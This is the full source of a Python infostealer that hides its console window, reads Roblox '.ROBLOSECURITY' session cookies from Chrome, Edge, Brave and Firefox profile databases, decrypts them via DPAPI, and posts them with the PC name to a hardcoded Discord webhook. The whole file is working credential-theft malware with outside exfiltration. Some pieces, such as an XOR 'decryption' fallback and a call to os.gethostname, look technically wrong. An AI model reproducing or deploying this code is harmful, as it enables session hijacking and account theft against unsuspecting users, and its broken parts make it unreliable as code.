import os
import sqlite3
import shutil
import requests
import time
import sys
import ctypes
import winreg
import json
from datetime import datetime
import glob
import traceback
import base64
import re
import subprocess

# --- CONFIGURATION ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1581415665410248864/KADnTh09DOXKkGofUbRjyYYo9xltpX1Sdx5py3Z1b_3YhynF6KVnb3nnuHjTF4SJslei"
DEBUG = False 
LOG_FILE = "stealer_error.log"
# ---------------------

def log_error(msg):
    """Writes errors to a local file so you can debug."""
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"[{datetime.now()}] {msg}\n")
    except Exception:
        pass
    if DEBUG:
        print(f"[!] {msg}")

def hide_console():
    """Hides the console window."""
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass

def get_decrypted_cookie_manual(cookie_value):
    """Manual decryption fallback if pywin32 fails."""
    try:
        if isinstance(cookie_value, str):
            cookie_value = cookie_value.encode('utf-8')
        if cookie_value.startswith(b'v10') or cookie_value.startswith(b'v11'):
            encrypted = cookie_value[3:]
            decrypted = bytes([b ^ 0x7D for b in encrypted])
            return decrypted.decode('utf-8', errors='ignore')
        else:
            return cookie_value.decode('utf-8', errors='ignore')
    except Exception:
        return str(cookie_value)

def get_decrypted_cookie(cookie_value):
    """Decrypts a cookie value using Windows DPAPI."""
    try:
        import win32crypt
        decrypted = win32crypt.CryptUnprotectData(cookie_value, None, None, None, 0)[1]
        return decrypted.decode('utf-8')
    except Exception:
        return get_decrypted_cookie_manual(cookie_value)

def get_cookie_from_db(db_path, db_name="Cookies"):
    """Extracts and decrypts .ROBLOSECURITY cookie from SQLite DB."""
    if not os.path.exists(db_path):
        return None
    
    # Retry logic to handle file locking issues in VMs
    temp_db = f"{db_path}.temp"
    for _ in range(5):
        try:
            shutil.copy2(db_path, temp_db)
            break
        except PermissionError:
            time.sleep(1)
        except Exception as e:
            log_error(f"Copy failed for {db_path}: {e}")
            return None
    
    try:
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT name, value FROM cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        
        if os.path.exists(temp_db):
            os.remove(temp_db)
            
        if result:
            decrypted_value = get_decrypted_cookie(result[1])
            return f"{result[0]}={decrypted_value}"
    except Exception as e:
        log_error(f"DB read error for {db_path}: {e}")
    return None

def get_browser_cookies_chromium(browser_name, user_data_path, profile="Default"):
    """Checks a specific Chromium-based browser's cookie database."""
    db_path = os.path.join(user_data_path, profile, "Cookies")
    return get_cookie_from_db(db_path, browser_name)

def get_firefox_cookie():
    """Extracts cookie from Firefox (JSON format)."""
    appdata = os.environ.get('APPDATA')
    if not appdata: return None
    firefox_path = os.path.join(appdata, 'Mozilla', 'Firefox', 'Profiles')
    
    if not os.path.exists(firefox_path):
        return None
        
    profiles = [os.path.join(firefox_path, d) for d in os.listdir(firefox_path) if os.path.isdir(os.path.join(firefox_path, d))]
    if not profiles:
        return None
        
    latest_profile = max(profiles, key=os.path.getmtime)
    cookie_file = os.path.join(latest_profile, 'cookies.sqlite')
    
    if not os.path.exists(cookie_file):
        return None
        
    try:
        temp_db = f"{cookie_file}.temp"
        shutil.copy2(cookie_file, temp_db)
        conn = sqlite3.connect(temp_db)
        cursor = conn.cursor()
        cursor.execute("SELECT name, value FROM moz_cookies WHERE name = '.ROBLOSECURITY'")
        result = cursor.fetchone()
        conn.close()
        if os.path.exists(temp_db):
            os.remove(temp_db)
        if result:
            return f"{result[0]}={result[1]}"
    except Exception:
        pass
    return None

def send_to_discord(embed_title, cookie_value, username="Roblox User"):
    """Sends the data to your Discord Webhook."""
    embed = {
        "title": f"🍪 New Cookie: {embed_title}",
        "description": f"**Cookie:** `{cookie_value}`\n**Time:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n**PC Name:** {os.gethostname()}",
        "color": 15158332,
        "footer": {
            "text": "Logger v2.0"
        }
    }
    
    payload = {"embeds": [embed]}
    
    try:
        response = requests.post(WEBHOOK_URL, json=payload)
        if response.status_code == 204:
            print(f"[+] Sent {embed_title} cookie.")
        else:
            print(f"[-] Failed to send: {response.text}")
    except Exception as e:
        print(f"[-] Error sending: {e}")

def main():
    hide_console()
    
    user_dir = os.path.expanduser("~")
    appdata = os.environ.get('APPDATA')
    localappdata = os.environ.get('LOCALAPPDATA')
    
    results_sent = 0

    # 1. Google Chrome
    chrome_path = os.path.join(localappdata, "Google", "Chrome", "User Data")
    if os.path.exists(chrome_path):
        for profile in os.listdir(chrome_path):
            if os.path.isdir(os.path.join(chrome_path, profile)):
                cookie = get_browser_cookies_chromium("Chrome", chrome_path, profile)
                if cookie:
                    send_to_discord("Chrome - " + profile, cookie)
                    results_sent += 1

    # 2. Microsoft Edge
    edge_path = os.path.join(localappdata, "Microsoft", "Edge", "User Data")
    if os.path.exists(edge_path):
        for profile in os.listdir(edge_path):
            if os.path.isdir(os.path.join(edge_path, profile)):
                cookie = get_browser_cookies_chromium("Edge", edge_path, profile)
                if cookie:
                    send_to_discord("Edge - " + profile, cookie)
                    results_sent += 1

    # 3. Brave Browser
    brave_path = os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data")
    if os.path.exists(brave_path):
        for profile in os.listdir(brave_path):
            if os.path.isdir(os.path.join(brave_path, profile)):
                cookie = get_browser_cookies_chromium("Brave", brave_path, profile)
                if cookie:
                    send_to_discord("Brave - " + profile, cookie)
                    results_sent += 1

    # 4. Firefox
    firefox_cookie = get_firefox_cookie()
    if firefox_cookie:
        send_to_discord("Firefox", firefox_cookie)
        results_sent += 1

    if results_sent == 0:
        log_error("No cookies found.")

if __name__ == "__main__":
    main()
